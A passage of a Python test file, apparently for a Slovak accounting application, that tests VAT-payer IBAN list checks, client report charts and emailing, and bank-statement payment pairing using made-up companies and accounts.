    assert C.delete(V + f"/rules/{seeded['id']}").json() == {"ok": True} and line("Parkovné v centre", 10)[1].count("pravidlo") == 0
    rules.seed(); db.commit()
    assert len(C.get(V + "/rules").json()["office"]) == 26 and db.one("SELECT active FROM proposal_rules WHERE id=?", (seeded["id"],))["active"] == -1
    db.run("UPDATE proposal_rules SET active=1 WHERE id=?", (seeded["id"],)); db.commit()        # ostatné skúšky počítajú s úplnými východiskovými pravidlami
    # model dostane pravidla v poradí platnosti: so vzorom textu firma pred kanceláriou, pravidlá len podľa partnera až za nimi
    fm = rules.for_model(rules.for_company(cid), "FP")
    assert fm[0]["scope"] == "firma" and fm[-2]["scope"] == "kancelária" and fm[-1].get("partner") == "SK2020111222" and "pattern" not in fm[-1] and all("rx" not in x and "prx" not in x for x in fm)


def _sk_iban(bank: str, number: int) -> str:
    """Platný slovenský IBAN na skúšky (kontrolné číslo mod 97)."""
    bban = f"{bank}{number:016d}"
    return f"SK{98 - int(bban + '282000') % 97:02d}{bban}"


def test_supplier_accounts_are_checked_against_the_list_notified_to_the_financial_administration(monkeypatch):
    """Zoznam účtov platiteľov DPH z Finančnej správy v samostatnom súbore; účet na prijatej faktúre,
    účty partnera v adresári a účty v príkaze na úhradu sa s ním porovnajú a k príkazu sa zapíše deň zoznamu; BIC pri ďalšom účte partnera;
    daň z finančných transakcií z výpisu ide na 538 (§ 67 ods. 2 postupov účtovania v znení od 1. 1. 2026)."""
    import re as _re
    from app import ai, bank as bankmod, db, fsiban, jobs
    a1, a2, other, foreign = _sk_iban("1100", 2901000001), _sk_iban("0900", 2901000002), _sk_iban("7500", 2901000003), "AT611904300234573201"
    item = lambda vat, iban: f"<ITEM><IC_DPH>{vat}</IC_DPH><ICO>90909001</ICO><IBAN>{iban}</IBAN><NAZOV_SUBJEKTU>Vymyslený dodávateľ, s. r. o.</NAZOV_SUBJEKTU><STAT>SK</STAT></ITEM>"
    xml = ("<?xml version='1.0' encoding='UTF-8'?><ZoznamPlatitDPHIBAN><Licencia>CC BY-NC-ND</Licencia><DatumAktualizacieZoznamu>24122026</DatumAktualizacieZoznamu><DS_DPH_IBAN>"
           + item("SK2020999001", a1) + item("SK2020999001", a2) + item("SK2020999003", _sk_iban("0200", 2901000009)) + "</DS_DPH_IBAN></ZoznamPlatitDPHIBAN>").encode()
    cid = C.post("/api/v1/companies", json={"name": "Platiteľ s ručením s. r. o.", "ico": "90909000", "ic_dph": "SK2020999000", "vat_payer": 1, "year": 2026, "iban": _sk_iban("1100", 2901000100)}).json()["id"]
    non = C.post("/api/v1/companies", json={"name": "Neplatiteľ bez ručenia s. r. o.", "vat_payer": 0, "year": 2026, "iban": _sk_iban("1100", 2901000101)}).json()["id"]
    V = f"/api/v1/c/{cid}"
    try:
        # bez zoznamu: nič sa neoveruje a program to povie
        if fsiban.PATH.exists():
            fsiban.PATH.unlink()
        assert C.get("/api/v1/fs-iban").json() == {"loaded": False} and fsiban.check("SK2020999001", a1) == "no_list" and fsiban.check("CZ12345678", a1) is None
        assert C.post("/api/v1/fs-iban/update").json()["note"].startswith("sťahovanie z verejných registrov je vypnuté")          # skúšky nič nesťahujú
        import pytest
        with pytest.raises(ValueError):
            fsiban.load_zip(b"<x><ITEM><IBAN>SK00</IBAN></ITEM></x>")
        st = fsiban.load_zip(xml)
        assert st["loaded"] and st["list_date"] == "2026-12-24" and (st["accounts"], st["payers"]) == (3, 2) and C.get("/api/v1/fs-iban").json()["accounts"] == 3
        con = __import__("sqlite3").connect(fsiban.PATH)
        assert [r[1] for r in con.execute("PRAGMA table_info(acc)")] == ["ic_dph", "iban"]; con.close()          # mená a adresy sa neukladajú
        assert [fsiban.check("sk 2020 999 001", x) for x in (a1, a2, other)] == ["listed", "listed", "not_listed"] and fsiban.check("SK2020999002", a1) == "no_accounts"
        # partner: hlavný účet v zozname, ďalší nie; BIC pri ďalšom účte; účet zo zoznamu, ktorý v adresári chýba
        pid = C.post(V + "/partners", json={"name": "Vymyslený dodávateľ, s. r. o.", "ico": "90909001", "ic_dph": "SK2020999001", "iban": a1}).json()["id"]
        assert C.post(V + f"/partners/{pid}/ibans", json={"iban": other, "bic": "zlé"}).status_code == 400
        x = C.post(V + f"/partners/{pid}/ibans", json={"iban": other, "bic": "cekoskbx", "note": "nový účet"})
        assert x.status_code == 200 and x.json()["bic"] == "CEKOSKBX", x.text
        assert next(p for p in C.get(V + "/lookups").json()["partners"] if p["id"] == pid)["ibans"][0]["bic"] == "CEKOSKBX"
        f = C.get(V + f"/partners/{pid}/fs-ibans").json()
        assert f["applies"] and f["ibans"] == {a1: "listed", other: "not_listed"} and f["missing"] == [a2] and f["state"]["list_date"] == "2026-12-24"
        abroad = C.post(V + "/partners", json={"name": "Lieferant GmbH", "ic_dph": "ATU12345678", "iban": foreign}).json()["id"]
        assert C.get(V + f"/partners/{abroad}/fs-ibans").json() == {"state": f["state"], "applies": False, "ibans": {}, "missing": []}
        # návrh prijatej faktúry: účet mimo zoznamu je upozornenie s dňom zoznamu a paragrafom; účet zo zoznamu nie
        doc = lambda iban, company=cid, partner=pid: ai.propose(company, {"kind": "FP", "partner_id": partner, "text": "Služby", "total": 123, "meta": {"iban": iban, "lines": [{"name": "Služby", "base": 100, "rate": 23}]}}, use_model=False)
        bad, good = doc(_sk_iban("0200", 2901000077)), doc(a1)
        assert "oznámil Finančnej správe (zoznam k 24.12.2026)" in bad["note"] and "§ 69 ods. 13 písm. c)" in bad["note"] and "Finančnej správe" not in good["note"] and bad["confidence"] < good["confidence"]
        # príkaz na úhradu: kontrola pred súborom, zápis k príkazu, BIC ďalšieho účtu v súbore
        d = C.post(V + "/documents", json={"kind": "FP", "partner_id": pid, "ext_number": "2026-55", "vs": "202655", "date_issue": "2026-12-01", "post": True, "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]})
        assert d.status_code == 200 and d.json()["status"] == "posted", d.text
        o = next(i for i in C.get(V + "/reports/open-items").json() if i["partner_id"] == pid and i["side"] == "P")
        it = lambda iban: {"items": [{"account": o["account"], "partner_id": pid, "ref": o["ref"], "iban": iban}]}
        assert C.post(V + "/export/sepa-check", json=it(a1)).json() == {"list_date": "2026-12-24", "loaded": True, "checked": 1, "not_listed": [], "no_accounts": []}
        chk = C.post(V + "/export/sepa-check", json=it(other)).json()
        assert chk["not_listed"] == [{"partner": "Vymyslený dodávateľ, s. r. o.", "iban": other}] and chk["checked"] == 1
        r = C.post(V + "/export/sepa.xml", json=it(other))
        assert r.status_code == 200 and f"<IBAN>{other}</IBAN>" in r.text and "<BICFI>CEKOSKBX</BICFI>" in r.text
        au = json.loads(db.one("SELECT detail FROM audit WHERE company_id=? AND action='export' AND obj='sepa' ORDER BY id DESC LIMIT 1", (cid,))["detail"])
        assert au["fs_iban"]["list_date"] == "2026-12-24" and au["fs_iban"]["not_listed"][0]["iban"] == other and au["fs_iban"]["checked"] == 1
        # firma, ktorá nie je platiteľ, neručí: nič sa neoveruje ani v návrhu
        p2 = C.post(f"/api/v1/c/{non}/partners", json={"name": "Vymyslený dodávateľ, s. r. o.", "ic_dph": "SK2020999001", "iban": a1}).json()["id"]
        assert "Finančnej správe" not in doc(_sk_iban("0200", 2901000077), non, p2)["note"]
        assert C.post(f"/api/v1/c/{non}/export/sepa-check", json={"items": []}).json()["loaded"] is None
        # nočná úloha je zapísaná; výpis: daň z finančných transakcií na 538
        assert "fs_iban" in jobs.REG and jobs.REG["fs_iban"]["whole"]
        from app import bankrows
        hit = lambda text: (bankrows.recognise({"amount": -1.0, "text": text}, [], set()) or {}).get("account") or next((r for r in bankmod.RULES if _re.search(r[0], text.lower())), [None, None])[1]
        assert hit("Daň z finančných transakcií 11/2026") == "538" and hit("DFT 11/2026") == "538" and hit("Poplatok za vedenie účtu") == "568"
    finally:
        if fsiban.PATH.exists():
            fsiban.PATH.unlink()


def test_client_charts_follow_the_overview_and_compare_only_with_a_year_kept_in_the_program():
    """Zóna klienta (bod 6): podklad grafov dáva tie isté výnosy a náklady ako prehľad, po mesiacoch a podľa skupín nákladov; predošlý rok je
    v odpovedi len vtedy, keď ho program vedie (má vlastné výnosy alebo náklady); uzávierkové zápisy a daň z príjmov v grafoch nie sú;
    majiteľ k údajom smie, fakturant a cudzia firma nie."""
    cid = C.post("/api/v1/companies", json={"name": "Grafová s. r. o.", "vat_payer": 0, "year": 2025}).json()["id"]
    V = f"/api/v1/c/{cid}"
    e = lambda date, md, d, amount, **kw: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, **kw}, headers={"x-year": date[:4]}).status_code
    assert {e("2025-01-02", "221", "411", 5000), e("2025-03-10", "221", "602", 1000), e("2025-03-20", "518", "221", 300), e("2025-07-05", "221", "602", 2000), e("2025-07-06", "591", "341", 150)} == {200}
    Y = {"x-year": "2025"}
    c = C.get(V + "/client/charts", headers=Y).json()
    assert c["year"] == 2025 and c["prev"] is None and (c["revenue"], c["costs"], c["result"]) == (3000.0, 300.0, 2700.0)          # 591 v nákladoch nie je
    assert [(m["m"], m["revenue"], m["costs"]) for m in c["months"] if m["revenue"] or m["costs"]] == [(3, 1000.0, 300.0), (7, 2000.0, 0.0)] and len(c["months"]) == 12
    assert c["cost_groups"] == [{"key": "sluzby", "label": "Služby", "amount": 300.0, "prev": None}] and c["last_month"] == 7
    assert C.patch(V, json={"year": 2026}).status_code == 200
    assert {e("2026-02-10", "221", "602", 1500), e("2026-02-11", "501", "221", 200), e("2026-02-12", "521", "331", 400), e("2026-05-03", "221", "604", 700), e("2026-05-04", "568", "221", 20, status="draft")} == {200}
    c, s = C.get(V + "/client/charts").json(), C.get(V + "/client/summary").json()
    assert (c["revenue"], c["costs"]) == (s["revenue"], s["costs"]) == (2200.0, 620.0)                                             # s návrhmi, ako prehľad
    assert c["prev"]["year"] == 2025 and (c["prev"]["revenue"], c["prev"]["costs"], c["prev"]["result"]) == (3000.0, 300.0, 2700.0)
    assert {g["key"]: (g["amount"], g["prev"]) for g in c["cost_groups"]} == {"material": (200.0, 0.0), "sluzby": (0.0, 300.0), "osobne": (400.0, 0.0), "financne": (20.0, 0.0)}
    p = C.get(V + "/client/charts?posted_only=1").json()
    assert p["costs"] == 600.0 == C.get(V + "/client/summary?posted_only=1").json()["costs"]
    assert c["outlook"] is None or set(c["outlook"]) == {"revenue", "costs", "result", "tax", "last_posted"}
    try:
        admin, u = _with_users({"owner": cid, "staff": cid})
        assert u["owner"].get(V + "/client/charts").status_code == 200 and u["staff"].get(V + "/client/charts").status_code == 403
        assert u["owner"].get(f"/api/v1/c/{CID}/client/charts").status_code == 403
    finally:
        _no_users()


def test_client_report_is_released_by_the_accountant_gets_additions_a_pdf_and_goes_out_by_mail(monkeypatch, tmp_path):
    """Zóna klienta (bod 6): výhľad a odhad dane vidí klient až po uvoľnení účtovníkom pri firme a roku; doplnky účtovníka idú do výhľadu a odhadu;
    PDF dostane klient až po uvoľnení, kancelária vždy; e-mailom posiela len účtovník a správca majiteľom s adresou alebo na e-mail firmy, s PDF
    v prílohe a zápisom v histórii. Účtovník - len návrhy nič z toho nemení ani neposiela."""
    import email as emaillib
    from app import db
    cid = C.post("/api/v1/companies", json={"name": "Správová skúšobná s. r. o.", "vat_payer": 0, "year": 2026, "email": "firma@example.sk"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    for m in range(1, 10):
        assert C.post(V + "/entries", json={"date": f"2026-{m:02d}-10", "md": "221", "d": "602", "amount": 6000}).status_code == 200
        assert C.post(V + "/entries", json={"date": f"2026-{m:02d}-28", "md": "518", "d": "221", "amount": 2000}).status_code == 200
    _calendar(monkeypatch, 2026, 10, 15)
    # režim jedného používateľa: správa sa dá pripraviť a stiahnuť, klientova obrazovka je bez výhľadu
    r = C.get(V + "/client-report").json()
    assert r["ready"] and not r["released"] and r["items"] == [] and r["can_send"] and r["mail"] is False and r["interim"]["vynosy"] == 54000
    assert [(x["key"], x["email"]) for x in r["recipients"]] == [("company", "firma@example.sk")]
    base = r["interim"]
    s = C.get(V + "/client/summary").json(); ch = C.get(V + "/client/charts").json()
    assert s["tax"] is None and not s["released"] and ch["outlook"] is None and not ch["released"] and "interim" not in ch and ch["revenue"] == 54000
    pdf = C.get(V + "/client/report.pdf"); assert pdf.status_code == 200 and pdf.content[:5] == b"%PDF-" and "Priebezny_vysledok_2026_Spravova" in pdf.headers["content-disposition"]
    assert C.get(V + "/client/report.pdf?lang=en").headers["content-disposition"].count("Interim_result_2026") == 2
    # doplnky: zlé sa odmietnu, dobré zmenia výhľad aj odhad dane
    bad = lambda items: C.put(V + "/client-report", json={"items": items}).status_code
    assert [bad([{"kind": "zisk", "amount": 5, "text": "x"}]), bad([{"kind": "cost", "amount": 0, "text": "x"}]), bad([{"kind": "cost", "amount": 5, "text": " "}]), bad([{"kind": "cost", "amount": "veľa", "text": "x"}])] == [400] * 4
    r = C.put(V + "/client-report", json={"items": [{"kind": "cost", "amount": 3000, "text": "odmeny za december"}, {"kind": "revenue", "amount": 1000, "text": "faktúra za december"}], "note": "Poznámka pre klienta"}).json()
    assert len(r["items"]) == 2 and r["note"] == "Poznámka pre klienta" and not r["released"] and r["updated_by"]
    it = C.get(V + "/client-report").json()["interim"]
    assert it["proj_vynosy"] == round(base["proj_vynosy"] + 1000, 2) and it["proj_naklady"] == round(base["proj_naklady"] + 3000, 2) and it["proj_vh"] == round(base["proj_vh"] - 2000, 2)
    assert it["odhad_dane"] < base["odhad_dane"] and (it["extra_revenue"], it["extra_cost"]) == (1000, 3000) and it["zaklad_dane"] == round(it["proj_vh"] + it["pripocitatelne"] - it["odpocitatelne"], 2)
    assert C.get(V + "/reports/interim").json()["proj_vh"] == base["proj_vh"]                 # výpočet bez doplnkov sa nezmenil
    assert C.put(V + "/client-report", json={"released": True}).json()["items"] == r["items"]  # čo v tele nie je, ostáva
    s = C.get(V + "/client/summary").json(); ch = C.get(V + "/client/charts").json()
    assert s["released"] and s["tax"]["estimate"] == it["odhad_dane"] and ch["outlook"]["result"] == it["proj_vh"] and [x["text"] for x in ch["outlook"]["added"]] == ["odmeny za december", "faktúra za december"]
    assert db.one("SELECT count(*) AS n FROM audit WHERE company_id=? AND obj='client_report' AND action='update'", (cid,))["n"] == 2
    assert C.post(V + "/client-report/send", json={"to": ["company"], "subject": "x", "text": "y"}).status_code == 400      # pošta nie je nastavená
    assert C.put(V + "/client-report", json={"released": False}).status_code == 200
    try:
        admin, u = _with_users({"owner": cid, "staff": cid, "accountant": cid, "junior": cid})
        uid = next(x["id"] for x in admin.get("/api/v1/users").json() if x["login"] == "u-owner")
        assert admin.patch(f"/api/v1/users/{uid}", json={"email": "majitelka@example.sk"}).status_code == 200
        aid = next(x["id"] for x in admin.get("/api/v1/users").json() if x["login"] == "u-accountant")
        assert admin.patch(f"/api/v1/users/{aid}", json={"email": "uctovnicka@example.sk"}).status_code == 200
        out = tmp_path / "posta"
        monkeypatch.setenv("DENNIK_MAIL_DIR", str(out)); monkeypatch.setenv("DENNIK_MAIL_FROM", "Portál <portal@example.sk>")
        # klient: bez uvoľnenia nič z výhľadu, správu kancelárie nevidí vôbec
        o = u["owner"]
        assert o.get(V + "/client/summary").json()["tax"] is None and o.get(V + "/client/charts").json()["outlook"] is None
        assert o.get(V + "/client/report.pdf").status_code == 403 and o.get(V + "/client-report").status_code == 403 and o.put(V + "/client-report", json={"released": True}).status_code == 403
        assert u["staff"].get(V + "/client/report.pdf").status_code == 403
        # účtovník - len návrhy správu vidí, ale nemení ani neposiela
        j = u["junior"]; jr = j.get(V + "/client-report").json()
        assert jr["can_send"] is False and j.put(V + "/client-report", json={"released": True}).status_code == 403 and j.post(V + "/client-report/send", json={"to": [str(uid)], "subject": "x", "text": "y"}).status_code == 403
        assert j.get(V + "/client/report.pdf").status_code == 200
        # účtovník uvoľní a pošle: majiteľka s adresou (skrytou), e-mail firmy
        a = u["accountant"]; ar = a.get(V + "/client-report").json()
        assert ar["mail"] and ar["can_send"] and [(x["key"], x["email"], x["owner"]) for x in ar["recipients"]] == [(str(uid), "m***a@example.sk", True), ("company", "firma@example.sk", False)]
        assert "priebežný výsledok 2026" in ar["subject"] and "Odhad dane z príjmov" in ar["text"] and ar["text"].endswith("accountant")
        assert "interim result 2026" in a.get(V + "/client-report?lang=en").json()["subject"]
        assert a.put(V + "/client-report", json={"released": True}).json()["updated_by"] == "accountant"
        assert o.get(V + "/client/summary").json()["tax"]["estimate"] == it["odhad_dane"] and o.get(V + "/client/report.pdf").status_code == 200
        send = lambda **k: a.post(V + "/client-report/send", json={"to": [str(uid), "company"], "subject": "Priebežný výsledok", "text": "Dobrý deň,\nposielam správu.", **k})
        # e-maily klientom sú predvolene vypnuté (tichý štart, 25. 12. 2026): nič neodíde, kým ich správca nepovolí; účtovník prepínač nemá
        from app import mailer
        r = send(); assert r.status_code == 403 and "E-maily klientom sú vypnuté" in r.json()["detail"] and not out.exists() and ar["mail_clients"] is False
        assert admin.get("/api/v1/mail").json()["clients"] == {"on": False, "at": None, "by": None} and a.put("/api/v1/mail", json={"clients": True}).status_code == 403
        sw = admin.put("/api/v1/mail", json={"clients": True}).json()["clients"]
        assert sw["on"] is True and sw["by"] == "Správca" and sw["at"] and a.get(V + "/client-report").json()["mail_clients"] is True
        assert db.one("SELECT count(*) AS n FROM audit WHERE obj='mail' AND action='update'")["n"] == 1 and admin.put("/api/v1/mail", json={"clients": True}).json()["clients"] == sw
        assert send(to=[]).status_code == 400 and send(to=["999"]).status_code == 400 and send(subject=" ").status_code == 400 and not out.exists()
        r = send(); assert r.status_code == 200 and r.json() == {"sent": 2, "failed": []}, r.text
        mails = [emaillib.message_from_bytes(f.read_bytes()) for f in sorted(out.iterdir())]
        assert sorted(m["To"] for m in mails) == ["firma@example.sk", "majitelka@example.sk"] and all(m["Reply-To"] == "uctovnicka@example.sk" and m["Auto-Submitted"] is None for m in mails)
        att = [p for p in mails[0].walk() if p.get_content_type() == "application/pdf"]
        assert len(att) == 1 and att[0].get_filename().startswith("Priebezny_vysledok_2026_") and att[0].get_payload(decode=True)[:5] == b"%PDF-"
        sent = a.get(V + "/client-report").json()["sent"]
        assert len(sent) == 1 and sent[0]["actor"] == "accountant" and sent[0]["to"] == ["owner <m***a@example.sk>", "Správová skúšobná s. r. o. <f***a@example.sk>"] and sent[0]["tax"] == it["odhad_dane"]
        assert admin.post(V + "/client-report/send", json={"to": ["company"], "subject": "Interim", "text": "Hello", "lang": "en"}).json()["sent"] == 1
        n_mails = len(list(out.iterdir()))
        assert admin.put("/api/v1/mail", json={"clients": False}).json()["clients"]["on"] is False and send().status_code == 403 and len(list(out.iterdir())) == n_mails      # vypnutie platí hneď
        # rok bez zaúčtovaných výnosov a nákladov: správu nie je z čoho pripraviť
        Y = {"x-year": "2027"}
        assert a.get(V + "/client-report", headers=Y).json()["ready"] is False and a.get(V + "/client/report.pdf", headers=Y).status_code == 400
    finally:
        (db.DATA_DIR / "posta.json").unlink(missing_ok=True)
        _no_users()


def test_startup_seeding_leaves_no_open_write_transaction():
    """Chyba zo skúšok v prehliadači: východiskové pravidlá návrhu sa pri štarte zapísali až po potvrdení číselníkov a nepotvrdený
    zápis držal databázu zamknutú pre iný proces (tools/admin.py hneď po štarte servera). Po seed_static nesmie ostať otvorená transakcia."""
    from app import db, seed
    last = db.one("SELECT id, seed FROM proposal_rules WHERE seed IS NOT NULL AND company_id IS NULL ORDER BY position DESC LIMIT 1")
    db.run("DELETE FROM proposal_rules WHERE id=?", (last["id"],)); db.commit()         # štart, pri ktorom je čo dosadiť
    seed.seed_static()
    assert db.one("SELECT count(*) AS n FROM proposal_rules WHERE seed=?", (last["seed"],))["n"] == 1 and not db.conn().in_transaction


def test_statement_pairing_knows_who_paid_and_whose_debt_was_paid():
    """Párovanie výpisu (bank.import_statement): 1. VS a suma na práve jednej otvorenej položke idú pred účtom protistrany - keď
    účet patrí inému partnerovi, je to návrh „platí iný subjekt“ na partnera faktúry a výpis čaká; 2. účet, ktorý v adresári nikto nemá, sa pozrie
    v zozname Finančnej správy (účet -> IČ DPH -> práve jeden partner), nič sa nekopíruje; 3. účet platiteľa sa naučí len z riadka spárovaného VS
    a sumou, keď sa platiteľ volá ako partner, až po zaúčtovaní výpisu, nie z platobnej brány; 4. bez VS alebo s VS, ktorý nesedí: partner podľa
    účtu a jeho jediná položka s tou sumou je návrh, s poznámkou, keď má tú istú sumu otvorenú aj iný partner."""
    from app import db, fsiban
    own, ib_b, ib_a, ib_g, ib_c, ib_x = (_sk_iban("1100", 2902000000 + n) for n in range(6))
    cid = C.post("/api/v1/companies", json={"name": "Párovacia s. r. o.", "vat_payer": 0, "year": 2026, "iban": own}).json()["id"]
    V = f"/api/v1/c/{cid}"
    mk = lambda name, **k: C.post(V + "/partners", json={"name": name, **k}).json()["id"]
    A, B = mk("Alfa odberateľ, s. r. o.", ico="80808001"), mk("Beta platiteľ, s. r. o.", ico="80808002", iban=ib_b)
    G = mk("Gama platiteľ DPH, a. s.", ico="80808003", ic_dph="SK2020888003")
    fv = lambda pid, price: C.post(V + "/invoices", json={"kind": "FV", "partner_id": pid, "date_issue": "2026-11-02", "lines": [{"text": "Služby", "qty": 1, "price": price, "account": "602"}], "post": True}).json()
    seq = iter(range(1, 99))
    def stmt(*rows):
        n = next(seq)
        ntry = "".join(f"""<Ntry><Amt Ccy="EUR">{amt:.2f}</Amt><CdtDbtInd>CRDT</CdtDbtInd><BookgDt><Dt>2026-11-{10 + n:02d}</Dt></BookgDt><NtryDtls><TxDtls>
          {f'<Refs><EndToEndId>/VS{vs}</EndToEndId></Refs>' if vs else ''}<RltdPties><Dbtr><Nm>{name}</Nm></Dbtr><DbtrAcct><Id><IBAN>{iban}</IBAN></Id></DbtrAcct></RltdPties>
          </TxDtls></NtryDtls></Ntry>""" for amt, vs, name, iban in rows)
        r = C.post(V + f"/inbox?filename=vypis{n}.xml", content=f"""<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt>
          <Id>P-{n}</Id><ElctrncSeqNb>{n}</ElctrncSeqNb><Acct><Id><IBAN>{own}</IBAN></Id></Acct>{ntry}</Stmt></BkToCstmrStmt></Document>""".encode())
        assert r.status_code == 200, r.text
        return r.json(), C.get(V + f"/documents/{r.json()['doc_id']}").json()
    ibans = lambda pid: [x["iban"] for x in db.q("SELECT iban FROM partner_ibans WHERE company_id=? AND partner_id=?", (cid, pid))]
    is_open = lambda vs: any(o["ref"] == vs for o in C.get(V + "/reports/open-items").json())
    try:
        if fsiban.PATH.exists():
            fsiban.PATH.unlink()
        # 1. B platí faktúru A so správnym VS: návrh na A s poznámkou, výpis čaká; účet B sa k A neuloží ani po schválení
        a1 = fv(A, 100)
        r, d = stmt((100, a1["vs"], "Beta platiteľ, s. r. o.", ib_b))
        row = d["entries"][0]
        assert r["stats"] == {"paired": 0, "schedule": 0, "rule": 1, "unmatched": 0} and d["status"] == "proposed" and (row["d"], row["partner_id"], row["ref"], row["status"]) == ("311", A, a1["vs"], "draft")
        assert d["meta"]["bank_notes"] == [f"11.11.2026 100,00 VS {a1['vs']}: platí iný subjekt: Beta platiteľ, s. r. o. - over"] and "learn_ibans" not in d["meta"]
        ok = lambda d: C.post(V + f"/documents/{d['id']}/rows/approve", json={"ids": d["groups"]["pairs"], "mode": "pairs"}).json()          # účtovník pár potvrdí, výpis sa zaúčtuje sám
        assert is_open(a1["vs"]) and ok(d)["status"] == "posted" and not is_open(a1["vs"]) and ibans(A) == []
        # 4. B platí bez VS a má práve jednu položku s tou sumou: len návrh; poznámka povie, že tú istú sumu má otvorenú aj A
        b1, a2 = fv(B, 250), fv(A, 250)
        r, d = stmt((250, None, "BETA GROUP HOLDING", ib_b))
        row = d["entries"][0]
        assert r["stats"]["rule"] == 1 and d["status"] == "proposed" and (row["d"], row["partner_id"], row["ref"], row["status"]) == ("311", B, b1["vs"], "draft")
        assert d["meta"]["bank_notes"] == ["12.11.2026 250,00: partner podľa účtu protistrany a suma, VS chýba - over (rovnakú sumu má otvorenú aj: Alfa odberateľ, s. r. o.)"]
        assert C.delete(V + f"/documents/{d['id']}").status_code == 200
        r, d = stmt((250, "999999", "BETA GROUP HOLDING", ib_b))            # VS, ktorý nesedí na nič
        assert d["entries"][0]["partner_id"] == B and "VS nesedí na žiadnu položku - over" in d["meta"]["bank_notes"][0] and d["status"] == "proposed"
        assert ok(d)["status"] == "posted" and not is_open(b1["vs"]) and is_open(a2["vs"])
        # účet neznámeho partnera bez položky s tou sumou ostáva nespárovaný ako doteraz
        r, d = stmt((77, None, "Niekto cudzí", ib_x))
        assert r["stats"]["unmatched"] == 1 and d["entries"][0]["d"] == "379.999" and "bank_notes" not in d["meta"]
        assert C.delete(V + f"/documents/{d['id']}").status_code == 200
        # 3. učenie: A zaplatí zo svojho, dosiaľ neznámeho účtu so správnym VS a volá sa ako partner -> po zaúčtovaní výpisu je účet pri A
        r, d = stmt((250, a2["vs"], "ALFA ODBERATEL s.r.o.", ib_a))
        assert r["stats"]["paired"] == 1 and d["status"] == "posted" and ibans(A) == [ib_a] and "learn_ibans" not in d["meta"]
        assert db.one("SELECT note FROM partner_ibans WHERE company_id=? AND iban=?", (cid, ib_a))["note"] == "z výpisu"
        assert db.one("SELECT count(*) AS n FROM audit WHERE company_id=? AND obj='partner_iban' AND detail LIKE '%z výpisu%'", (cid,))["n"] == 1
        # výpis, ktorý čaká na účtovníka, učí až pri schválení - a len riadok, ktorý ostal tak, ako ho program spároval
        b2, b3 = fv(B, 310), fv(B, 320)
        db.run("UPDATE partners SET iban=NULL WHERE id=?", (B,)); db.commit()
        r, d = stmt((310, b2["vs"], "Beta platiteľ s.r.o.", ib_b), (5, None, "Neznámy", ib_x))
        assert d["status"] == "proposed" and d["meta"]["learn_ibans"][0]["iban"] == ib_b and ibans(B) == []
        assert C.post(V + f"/documents/{d['id']}/post", json={"force": True}).json()["status"] == "posted" and ibans(B) == [ib_b]
        # platobná brána: z jedného účtu platia v jednom výpise dvaja partneri (mená sedia) -> nenaučí sa nič; cudzie meno platiteľa tiež nič
        a3, a4 = fv(A, 40), fv(A, 45)
        r, d = stmt((40, a3["vs"], "Alfa odberateľ, s. r. o.", ib_g), (320, b3["vs"], "Beta platiteľ, s. r. o.", ib_g), (45, a4["vs"], "PayGate Europe", ib_x))
        assert r["stats"]["paired"] == 3 and d["status"] == "posted" and "learn_ibans" not in d["meta"] and ibans(A) == [ib_a] and ibans(B) == [ib_b]
        assert db.one("SELECT count(*) AS n FROM partner_ibans WHERE company_id=? AND iban IN (?, ?)", (cid, ib_g, ib_x))["n"] == 0
        # naučený účet potom určí partnera aj bez VS (bod 4) a pri cudzej faktúre povie, kto platil (bod 1)
        a5, g1 = fv(A, 510), fv(G, 520)
        r, d = stmt((510, None, "A. O.", ib_a), (520, g1["vs"], "ALFA ODBERATEL s.r.o.", ib_a))
        assert [(e["partner_id"], e["ref"]) for e in sorted(d["entries"], key=lambda e: e["amount"])] == [(A, a5["vs"]), (G, g1["vs"])] and d["status"] == "proposed"
        assert "VS chýba - over" in d["meta"]["bank_notes"][0] and "platí iný subjekt: Alfa odberateľ, s. r. o. - over" in d["meta"]["bank_notes"][1] and "learn_ibans" not in d["meta"]
        assert C.delete(V + f"/documents/{d['id']}").status_code == 200
        # 2. zoznam Finančnej správy opačne: účet -> IČ DPH -> práve jeden partner; do účtov partnera sa nič nezapíše
        item = lambda vat, iban: f"<ITEM><IC_DPH>{vat}</IC_DPH><ICO>80808003</ICO><IBAN>{iban}</IBAN><NAZOV_SUBJEKTU>x</NAZOV_SUBJEKTU><STAT>SK</STAT></ITEM>"
        fsiban.load_zip(("<?xml version='1.0' encoding='UTF-8'?><ZoznamPlatitDPHIBAN><DatumAktualizacieZoznamu>24122026</DatumAktualizacieZoznamu><DS_DPH_IBAN>"
                         + item("SK2020888003", ib_c) + item("SK2020888009", ib_x) + "</DS_DPH_IBAN></ZoznamPlatitDPHIBAN>").encode())
        assert fsiban.payers_for([ib_c, "SK00"]) == {ib_c: {"SK2020888003"}}
        con = __import__("sqlite3").connect(fsiban.PATH); assert "acc_iban" in {r[0] for r in con.execute("SELECT name FROM sqlite_master WHERE type='index'")}; con.close()
        r, d = stmt((520, None, "G. P.", ib_c))
        assert (d["entries"][0]["partner_id"], d["entries"][0]["ref"], d["status"]) == (G, g1["vs"], "proposed") and "VS chýba - over" in d["meta"]["bank_notes"][0] and ibans(G) == []
        assert C.delete(V + f"/documents/{d['id']}").status_code == 200
        r, d = stmt((510, a5["vs"], "Gama platiteľ DPH, a. s.", ib_c))          # platiteľ zo zoznamu platí faktúru A
        assert d["entries"][0]["partner_id"] == A and "platí iný subjekt: Gama platiteľ DPH, a. s. - over" in d["meta"]["bank_notes"][0]
        assert C.delete(V + f"/documents/{d['id']}").status_code == 200
        # to isté IČ DPH u dvoch partnerov firmy: zoznam nikoho neurčí
        mk("Gama dvojník, a. s.", ic_dph="SK 2020888003")
        r, d = stmt((520, None, "G. P.", ib_c))
        assert d["entries"][0]["d"] == "379.999" and d["entries"][0]["partner_id"] is None and r["stats"]["unmatched"] == 1
    finally:
        if fsiban.PATH.exists():
            fsiban.PATH.unlink()


def _terms_pdf(text):
    from fpdf import FPDF
    import pathlib
    f = FPDF(); f.add_page(); f.add_font("Fira", "", str(pathlib.Path(__file__).parent.parent / "app" / "fonts" / "FiraSans-Regular.ttf")); f.set_font("Fira", size=11)
    f.multi_cell(0, 6, text)
    return bytes(f.output())


def test_workload_counts_work_always_and_time_only_as_the_terms_promise(monkeypatch):
    """Prácnosť firiem: objem práce (doklady podľa druhu, riadky denníka, uzavreté obdobia DPH) je z údajov programu vždy. Čas práce
